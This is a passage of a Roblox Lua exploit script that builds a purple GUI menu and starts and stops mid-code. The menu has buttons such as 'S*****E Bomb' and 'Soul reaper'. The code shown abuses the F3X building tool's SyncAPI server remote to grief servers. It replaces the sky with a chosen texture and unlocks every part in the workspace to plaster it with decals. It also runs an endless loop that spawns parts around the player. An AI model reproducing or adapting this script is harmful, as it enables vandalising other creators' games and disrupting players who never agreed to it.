G2L["7a"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["7b"] = Instance.new("LocalScript", G2L["7a"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["7c"] = Instance.new("TextButton", G2L["75"]);
G2L["7c"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["7c"]["BackgroundTransparency"] = 0.5;
G2L["7c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7c"]["BorderSizePixel"] = 0;
G2L["7c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["7c"]["Position"] = UDim2.new(0.02802, 0, 0.1526, 0);
G2L["7c"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["7c"]["Text"] = [[Floating pad]];
G2L["7c"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["7c"]["TextScaled"] = true;
G2L["7c"]["TextSize"] = 14;
G2L["7c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["7d"] = Instance.new("LocalScript", G2L["7c"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["7e"] = Instance.new("TextButton", G2L["75"]);
G2L["7e"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["7e"]["BackgroundTransparency"] = 0.5;
G2L["7e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7e"]["BorderSizePixel"] = 0;
G2L["7e"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["7e"]["Position"] = UDim2.new(0.37496, 0, 0.1526, 0);
G2L["7e"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["7e"]["Text"] = [[John Doe(needs F3X and HD Admin i think)]];
G2L["7e"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["7e"]["TextScaled"] = true;
G2L["7e"]["TextSize"] = 14;
G2L["7e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["7f"] = Instance.new("LocalScript", G2L["7e"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["80"] = Instance.new("TextButton", G2L["75"]);
G2L["80"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["80"]["BackgroundTransparency"] = 0.5;
G2L["80"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["80"]["BorderSizePixel"] = 0;
G2L["80"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["80"]["Position"] = UDim2.new(0.7168, 0, 0.02273, 0);
G2L["80"]["RichText"] = true;
G2L["80"]["Size"] = UDim2.new(0, 99, 0, 30);
G2L["80"]["Text"] = [[Soul reaper(needs HD Admin i think)]];
G2L["80"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["80"]["TextScaled"] = true;
G2L["80"]["TextSize"] = 14;
G2L["80"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["81"] = Instance.new("LocalScript", G2L["80"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["82"] = Instance.new("TextButton", G2L["75"]);
G2L["82"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["82"]["BackgroundTransparency"] = 0.5;
G2L["82"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["82"]["BorderSizePixel"] = 0;
G2L["82"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["82"]["Position"] = UDim2.new(0.7168, 0, 0.1526, 0);
G2L["82"]["Size"] = UDim2.new(0, 99, 0, 30);
G2L["82"]["Text"] = [[Mesh disco/Disco mesh]];
G2L["82"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["82"]["TextScaled"] = true;
G2L["82"]["TextSize"] = 14;
G2L["82"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["83"] = Instance.new("LocalScript", G2L["82"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["84"] = Instance.new("TextButton", G2L["75"]);
G2L["84"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["84"]["BackgroundTransparency"] = 0.5;
G2L["84"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["84"]["BorderSizePixel"] = 0;
G2L["84"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["84"]["Position"] = UDim2.new(0.02802, 0, 0.29221, 0);
G2L["84"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["84"]["Text"] = [[R6(HD)]];
G2L["84"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["84"]["TextScaled"] = true;
G2L["84"]["TextSize"] = 14;
G2L["84"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["85"] = Instance.new("LocalScript", G2L["84"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["86"] = Instance.new("TextButton", G2L["75"]);
G2L["86"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["86"]["BackgroundTransparency"] = 0.5;
G2L["86"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["86"]["BorderSizePixel"] = 0;
G2L["86"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["86"]["Position"] = UDim2.new(0.37418, 0, 0.29221, 0);
G2L["86"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["86"]["Text"] = [[RE(HD)]];
G2L["86"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["86"]["TextScaled"] = true;
G2L["86"]["TextSize"] = 14;
G2L["86"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["87"] = Instance.new("LocalScript", G2L["86"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["88"] = Instance.new("TextButton", G2L["75"]);
G2L["88"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["88"]["BackgroundTransparency"] = 0.5;
G2L["88"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["88"]["BorderSizePixel"] = 0;
G2L["88"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["88"]["Position"] = UDim2.new(0.7152, 0, 0.29221, 0);
G2L["88"]["Size"] = UDim2.new(0, 99, 0, 30);
G2L["88"]["Text"] = [[R15(HD)]];
G2L["88"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["88"]["TextScaled"] = true;
G2L["88"]["TextSize"] = 14;
G2L["88"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["89"] = Instance.new("LocalScript", G2L["88"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["8a"] = Instance.new("TextButton", G2L["75"]);
G2L["8a"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["8a"]["BackgroundTransparency"] = 0.5;
G2L["8a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["8a"]["BorderSizePixel"] = 0;
G2L["8a"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["8a"]["Position"] = UDim2.new(0.02802, 0, 0.42532, 0);
G2L["8a"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["8a"]["Text"] = [[S*****E Bomb]];
G2L["8a"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["8a"]["TextScaled"] = true;
G2L["8a"]["TextSize"] = 14;
G2L["8a"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["8b"] = Instance.new("LocalScript", G2L["8a"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["8c"] = Instance.new("TextButton", G2L["75"]);
G2L["8c"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["8c"]["BackgroundTransparency"] = 0.5;
G2L["8c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["8c"]["BorderSizePixel"] = 0;
G2L["8c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["8c"]["Position"] = UDim2.new(0.37418, 0, 0.42532, 0);
G2L["8c"]["Size"] = UDim2.new(0, 122, 0, 30);
G2L["8c"]["Text"] = [[S*****E Bomb V2]];
G2L["8c"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["8c"]["TextScaled"] = true;
G2L["8c"]["TextSize"] = 14;
G2L["8c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["8d"] = Instance.new("LocalScript", G2L["8c"]);



-- StarterGui.ScreenGui.Frame.localplayer.TextButton
G2L["8e"] = Instance.new("TextButton", G2L["75"]);
G2L["8e"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["8e"]["BackgroundTransparency"] = 0.5;
G2L["8e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["8e"]["BorderSizePixel"] = 0;
G2L["8e"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["8e"]["Position"] = UDim2.new(0.7152, 0, 0.42532, 0);
G2L["8e"]["Size"] = UDim2.new(0, 99, 0, 30);
G2L["8e"]["Text"] = [[Thomas]];
G2L["8e"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["8e"]["TextScaled"] = true;
G2L["8e"]["TextSize"] = 14;
G2L["8e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.TextButton.LocalScript
G2L["8f"] = Instance.new("LocalScript", G2L["8e"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame
G2L["90"] = Instance.new("ScrollingFrame", G2L["75"]);
G2L["90"]["Active"] = true;
G2L["90"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["90"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["90"]["BorderSizePixel"] = 0;
G2L["90"]["Position"] = UDim2.new(0.02555, 0, 0.59091, 0);
G2L["90"]["ScrollBarImageColor3"] = Color3.fromRGB(0, 0, 0);
G2L["90"]["Size"] = UDim2.new(0, 200, 0, 115);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.UIGradient
G2L["91"] = Instance.new("UIGradient", G2L["90"]);
G2L["91"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.TextLabel
G2L["92"] = Instance.new("TextLabel", G2L["90"]);
G2L["92"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["92"]["BackgroundTransparency"] = 1;
G2L["92"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["92"]["BorderSizePixel"] = 0;
G2L["92"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["92"]["Size"] = UDim2.new(0, 186, 0, 24);
G2L["92"]["Text"] = [[PRESET IDS]];
G2L["92"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["92"]["TextScaled"] = true;
G2L["92"]["TextSize"] = 14;
G2L["92"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.UIListLayout
G2L["93"] = Instance.new("UIListLayout", G2L["90"]);
G2L["93"]["SortOrder"] = Enum.SortOrder.LayoutOrder;


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["94"] = Instance.new("ImageButton", G2L["90"]);
G2L["94"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["94"]["BackgroundTransparency"] = 1;
G2L["94"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["94"]["BorderSizePixel"] = 0;
G2L["94"]["Image"] = [[rbxassetid://74695241693105]];
G2L["94"]["Position"] = UDim2.new(0, 0, 0.03896, 0);
G2L["94"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["95"] = Instance.new("LocalScript", G2L["94"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["96"] = Instance.new("ImageButton", G2L["90"]);
G2L["96"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["96"]["BackgroundTransparency"] = 1;
G2L["96"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["96"]["BorderSizePixel"] = 0;
G2L["96"]["Image"] = [[rbxassetid://135803844259408]];
G2L["96"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["96"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["97"] = Instance.new("LocalScript", G2L["96"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["98"] = Instance.new("ImageButton", G2L["90"]);
G2L["98"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["98"]["BackgroundTransparency"] = 1;
G2L["98"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["98"]["BorderSizePixel"] = 0;
G2L["98"]["Image"] = [[rbxassetid://94617537741176]];
G2L["98"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["98"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["99"] = Instance.new("LocalScript", G2L["98"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["9a"] = Instance.new("ImageButton", G2L["90"]);
G2L["9a"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["9a"]["BackgroundTransparency"] = 1;
G2L["9a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9a"]["BorderSizePixel"] = 0;
G2L["9a"]["Image"] = [[rbxassetid://94772004123928]];
G2L["9a"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["9a"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["9b"] = Instance.new("LocalScript", G2L["9a"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["9c"] = Instance.new("ImageButton", G2L["90"]);
G2L["9c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["9c"]["BackgroundTransparency"] = 1;
G2L["9c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9c"]["BorderSizePixel"] = 0;
G2L["9c"]["Image"] = [[rbxassetid://110039808033753]];
G2L["9c"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["9c"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["9d"] = Instance.new("LocalScript", G2L["9c"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["9e"] = Instance.new("ImageButton", G2L["90"]);
G2L["9e"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["9e"]["BackgroundTransparency"] = 1;
G2L["9e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9e"]["BorderSizePixel"] = 0;
G2L["9e"]["Image"] = [[rbxassetid://18889618673]];
G2L["9e"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["9e"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["9f"] = Instance.new("LocalScript", G2L["9e"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["a0"] = Instance.new("ImageButton", G2L["90"]);
G2L["a0"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["a0"]["BackgroundTransparency"] = 1;
G2L["a0"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["a0"]["BorderSizePixel"] = 0;
G2L["a0"]["Image"] = [[rbxassetid://107291373883291]];
G2L["a0"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["a0"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["a1"] = Instance.new("LocalScript", G2L["a0"]);



-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton
G2L["a2"] = Instance.new("ImageButton", G2L["90"]);
G2L["a2"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["a2"]["BackgroundTransparency"] = 1;
G2L["a2"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["a2"]["BorderSizePixel"] = 0;
G2L["a2"]["Image"] = [[rbxassetid://129236749263692]];
G2L["a2"]["Position"] = UDim2.new(0, 0, 0.15747, 0);
G2L["a2"]["Size"] = UDim2.new(0, 186, 0, 73);


-- StarterGui.ScreenGui.Frame.localplayer.ScrollingFrame.ImageButton.LocalScript
G2L["a3"] = Instance.new("LocalScript", G2L["a2"]);



-- StarterGui.ScreenGui.Frame.LocalScript
G2L["a4"] = Instance.new("LocalScript", G2L["2"]);



-- StarterGui.ScreenGui.Frame.rainbowthingy
G2L["a5"] = Instance.new("LocalScript", G2L["2"]);
G2L["a5"]["Name"] = [[rainbowthingy]];


-- StarterGui.ScreenGui.Frame.main.ImageLabel.LocalScript
local function C_17()
local script = G2L["17"];
	local imageLabel = script.Parent
	
	local textBox = imageLabel.Parent:WaitForChild("TextBox") 
	
	local function updateImage()
		local inputText = textBox.Text
		local assetId = string.match(inputText, "%d+")
	
		if assetId then
			imageLabel.Image = "rbxassetid://" .. assetId
		else
	
			imageLabel.Image = ""
		end
	end
	textBox:GetPropertyChangedSignal("Text"):Connect(updateImage)
	textBox.FocusLost:Connect(updateImage)
	
end;
task.spawn(C_17);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_1a()
local script = G2L["1a"];
	script.Parent.MouseButton1Click:Connect(function()
	
	local textbox = script.Parent.Parent.TextBox.Text
	local player = game.Players.LocalPlayer
	local char = player.Character
	local tool
	for i,v in player:GetDescendants() do
		if v.Name == "SyncAPI" then
			tool = v.Parent
		end
	end
	for i,v in game.ReplicatedStorage:GetDescendants() do
		if v.Name == "SyncAPI" then
			tool = v.Parent
		end
	end
	remote = tool.SyncAPI.ServerEndpoint
	function _(args)
		remote:InvokeServer(unpack(args))
	end
	function SetCollision(part,boolean)
		local args = {
			[1] = "SyncCollision",
			[2] = {
				[1] = {
					["Part"] = part,
					["CanCollide"] = boolean
				}
			}
		}
		_(args)
	end
	function SetAnchor(boolean,part)
		local args = {
			[1] = "SyncAnchor",
			[2] = {
				[1] = {
					["Part"] = part,
					["Anchored"] = boolean
				}
			}
		}
		_(args)
	end
	function CreatePart(cf,parent)
		local args = {
			[1] = "CreatePart",
			[2] = "Normal",
			[3] = cf,
			[4] = parent
		}
		_(args)
	end
	function DestroyPart(part)
		local args = {
			[1] = "Remove",
			[2] = {
				[1] = part
			}
		}
		_(args)
	end
	function MovePart(part,cf)
		local args = {
			[1] = "SyncMove",
			[2] = {
				[1] = {
					["Part"] = part,
					["CFrame"] = cf
				}
			}
		}
		_(args)
	end
	function Resize(part,size,cf)
		local args = {
			[1] = "SyncResize",
			[2] = {
				[1] = {
					["Part"] = part,
					["CFrame"] = cf,
					["Size"] = size
				}
			}
		}
		_(args)
	end
	function AddMesh(part)
		local args = {
			[1] = "CreateMeshes",
			[2] = {
				[1] = {
					["Part"] = part
				}
			}
		}
		_(args)
	end
	function SetMesh(part,meshid)
		local args = {
			[1] = "SyncMesh",
			[2] = {
				[1] = {
					["Part"] = part,
					["MeshId"] = "rbxassetid://"..meshid
				}
			}
		}
		_(args)
	end
	function SetTexture(part, texid)
		local args = {
			[1] = "SyncMesh",
			[2] = {
				[1] = {
					["Part"] = part,
					["TextureId"] = "rbxassetid://"..texid
				}
			}
		}
		_(args)
	end
	function SetName(part, stringg)
		local args = {
			[1] = "SetName",
			[2] = {
				[1] = part
			},
			[3] = stringg
		}
		_(args)
	end
	function MeshResize(part,size)
		local args = {
			[1] = "SyncMesh",
			[2] = {
				[1] = {
					["Part"] = part,
					["Scale"] = size
				}
			}
		}
		_(args)
	end
	function Weld(part1, part2,lead)
		local args = {
			[1] = "CreateWelds",
			[2] = {
				[1] = part1,
				[2] = part2
			},
			[3] = lead
		}
		_(args)
	end
	function SetLocked(part,boolean)
		local args = {
			[1] = "SetLocked",
			[2] = {
				[1] = part
			},
			[3] = boolean
		}
		_(args)
	end
	function SetTrans(part,int)
		local args = {
			[1] = "SyncMaterial",
			[2] = {
				[1] = {
					["Part"] = part,
					["Transparency"] = int
				}
			}
		}
		_(args)
	end
	function CreateSpotlight(part)
		local args = {
			[1] = "CreateLights",
			[2] = {
				[1] = {
					["Part"] = part,
					["LightType"] = "SpotLight"
				}
			}
		}
		_(args)
	end
	function SyncLighting(part,brightness)
		local args = {
			[1] = "SyncLighting",
			[2] = {
				[1] = {
					["Part"] = part,
					["LightType"] = "SpotLight",
					["Brightness"] = brightness
				}
			}
		}
		_(args)
	end
	function Color(part,color)
		local args = {
			[1] = "SyncColor",
			[2] = {
				[1] = {
					["Part"] = part,
					["Color"] = color,
					["UnionColoring"] = false
				}
			}
		}
		_(args)
	end
	function SpawnDecal(part,side)
		local args = {
			[1] = "CreateTextures",
			[2] = {
				[1] = {
					["Part"] = part,
					["Face"] = side,
					["TextureType"] = "Decal"
				}
			}
		}
		_(args)
	end
	function AddDecal(part,asset,side)
		local args = {
			[1] = "SyncTexture",
			[2] = {
				[1] = {
					["Part"] = part,
					["Face"] = side,
					["TextureType"] = "Decal",
					["Texture"] = "rbxassetid://".. asset
				}
			}
		}
		_(args)
	end
	function Sky(id)
		e = char.HumanoidRootPart.CFrame.x
		f = char.HumanoidRootPart.CFrame.y
		g = char.HumanoidRootPart.CFrame.z
		CreatePart(CFrame.new(math.floor(e),math.floor(f),math.floor(g)) + Vector3.new(0,6,0),workspace)
		for i,v in game.Workspace:GetDescendants() do
			if v:IsA("BasePart") and v.CFrame.x == math.floor(e) and v.CFrame.z == math.floor(g) then
				SetName(v,"Sky")
				AddMesh(v)
				SetMesh(v,"8006679977")
				SetTexture(v,id)
				MeshResize(v,Vector3.new(50,50,50))
				SetLocked(v,true)
			end
		end
	end
		Sky(textbox)
		
	end)
end;
task.spawn(C_1a);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_1d()
local script = G2L["1d"];
	script.Parent.MouseButton1Click:Connect(function()
		local textbox = script.Parent.Parent.TextBox.Text
		local player = game.Players.LocalPlayer
		local char = player.Character
		local tool
		for i,v in player:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		for i,v in game.ReplicatedStorage:GetDescendants() do
			if v.Name == "SyncAPI" then
				tool = v.Parent
			end
		end
		--craaa
		remote = tool.SyncAPI.ServerEndpoint
		function _(args)
			remote:InvokeServer(unpack(args))
		end
		function SetCollision(part,boolean)
			local args = {
				[1] = "SyncCollision",
				[2] = {
					[1] = {
						["Part"] = part,
						["CanCollide"] = boolean
					}
				}
			}
			_(args)
		end
		function SetAnchor(boolean,part)
			local args = {
				[1] = "SyncAnchor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Anchored"] = boolean
					}
				}
			}
			_(args)
		end
		function CreatePart(cf,parent)
			local args = {
				[1] = "CreatePart",
				[2] = "Normal",
				[3] = cf,
				[4] = parent
			}
			_(args)
		end
		function DestroyPart(part)
			local args = {
				[1] = "Remove",
				[2] = {
					[1] = part
				}
			}
			_(args)
		end
		function MovePart(part,cf)
			local args = {
				[1] = "SyncMove",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf
					}
				}
			}
			_(args)
		end
		function Resize(part,size,cf)
			local args = {
				[1] = "SyncResize",
				[2] = {
					[1] = {
						["Part"] = part,
						["CFrame"] = cf,
						["Size"] = size
					}
				}
			}
			_(args)
		end
		function AddMesh(part)
			local args = {
				[1] = "CreateMeshes",
				[2] = {
					[1] = {
						["Part"] = part
					}
				}
			}
			_(args)
		end
	
		function SetMesh(part,meshid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["MeshId"] = "rbxassetid://"..meshid
					}
				}
			}
			_(args)
		end
		function SetTexture(part, texid)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["TextureId"] = "rbxassetid://"..texid
					}
				}
			}
			_(args)
		end
		function SetName(part, stringg)
			local args = {
				[1] = "SetName",
				[2] = {
					[1] = part
				},
				[3] = stringg
			}
	
			_(args)
		end
		function MeshResize(part,size)
			local args = {
				[1] = "SyncMesh",
				[2] = {
					[1] = {
						["Part"] = part,
						["Scale"] = size
					}
				}
			}
			_(args)
		end
		function Weld(part1, part2,lead)
			local args = {
				[1] = "CreateWelds",
				[2] = {
					[1] = part1,
					[2] = part2
				},
				[3] = lead
			}
			_(args)
	
		end
		function SetLocked(part,boolean)
			local args = {
				[1] = "SetLocked",
				[2] = {
					[1] = part
				},
				[3] = boolean
			}
			_(args)
		end
		function SetTrans(part,int)
			local args = {
				[1] = "SyncMaterial",
				[2] = {
					[1] = {
						["Part"] = part,
						["Transparency"] = int
					}
				}
			}
			_(args)
		end
		function CreateSpotlight(part)
			local args = {
				[1] = "CreateLights",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight"
					}
				}
			}
			_(args)
		end
		function SyncLighting(part,brightness)
			local args = {
				[1] = "SyncLighting",
				[2] = {
					[1] = {
						["Part"] = part,
						["LightType"] = "SpotLight",
						["Brightness"] = brightness
					}
				}
			}
			_(args)
		end
		function Color(part,color)
			local args = {
				[1] = "SyncColor",
				[2] = {
					[1] = {
						["Part"] = part,
						["Color"] = color --[[Color3]],
						["UnionColoring"] = false
					}
				}
			}
			_(args)
		end
		function SpawnDecal(part,side)
			local args = {
				[1] = "CreateTextures",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal"
					}
				}
			}
	
			_(args)
		end
		function AddDecal(part,asset,side)
			local args = {
				[1] = "SyncTexture",
				[2] = {
					[1] = {
						["Part"] = part,
						["Face"] = side,
						["TextureType"] = "Decal",
						["Texture"] = "rbxassetid://".. asset
					}
				}
			}
			_(args)
		end
	
		function spam(id)
			for i,v in game.workspace:GetDescendants() do
				if v:IsA("BasePart") then
					spawn(function()
						SetLocked(v,false)
						SpawnDecal(v,Enum.NormalId.Front)
						AddDecal(v,id,Enum.NormalId.Front)
	
						SpawnDecal(v,Enum.NormalId.Back)
						AddDecal(v,id,Enum.NormalId.Back)
	
						SpawnDecal(v,Enum.NormalId.Right)
						AddDecal(v,id,Enum.NormalId.Right)
	
						SpawnDecal(v,Enum.NormalId.Left)
						AddDecal(v,id,Enum.NormalId.Left)
	
						SpawnDecal(v,Enum.NormalId.Bottom)
						AddDecal(v,id,Enum.NormalId.Bottom)
	
						SpawnDecal(v,Enum.NormalId.Top)
						AddDecal(v,id,Enum.NormalId.Top)
					end)
				end
			end 
		end
		spam(textbox)
	
	end)
	
end;
task.spawn(C_1d);
-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
local function C_20()
local script = G2L["20"];
	script.Parent.MouseButton1Click:Connect(function()
		--i just copy and pasted the script from my gui, veri cool
		local button = script.Parent
		local textbox = script.Parent.Parent.TextBox
	
		button.MouseButton1Click:Connect(function()
			local assetId = textbox.Text
			if assetId == "" then return end
			if not assetId:find("rbxassetid://") then
				assetId = "rbxassetid://" .. assetId
			end
	
			local Players = game:GetService("Players")
			local player = Players.LocalPlayer
			local char = player.Character or player.CharacterAdded:Wait()
			local backpack = player.Backpack
	
			local function getf3x()
				for _, v in ipairs(backpack:GetChildren()) do
					if v:FindFirstChild("SyncAPI") then
						return v
					end
				end
				for _, v in ipairs(char:GetChildren()) do
					if v:FindFirstChild("SyncAPI") then
						return v
					end
				end
				return nil
			end
	
			local f3x = getf3x()
			if not f3x then
				warn("where yo btools at")
				return
			end
	
			local remote = f3x.SyncAPI.ServerEndpoint
	
			local function call(a)
				return remote:InvokeServer(unpack(a))
			end
	
			while wait(0.05) do
				task.spawn(function()
					local e = char.HumanoidRootPart.CFrame.x + math.random(-500, 500)
					local f = char.HumanoidRootPart.CFrame.y
					local g = char.HumanoidRootPart.CFrame.z + math.random(-500, 500)
	
					local particle = remote:InvokeServer("CreatePart", "Normal", CFrame.new(math.floor(e), math.floor(f), math.floor(g)) + Vector3.new(0,6,0), workspace)
	
					call({ "SyncMaterial", { { Part = particle, Transparency = 1 } } })
					call({
						"SyncResize",
						{{
							Part = particle,
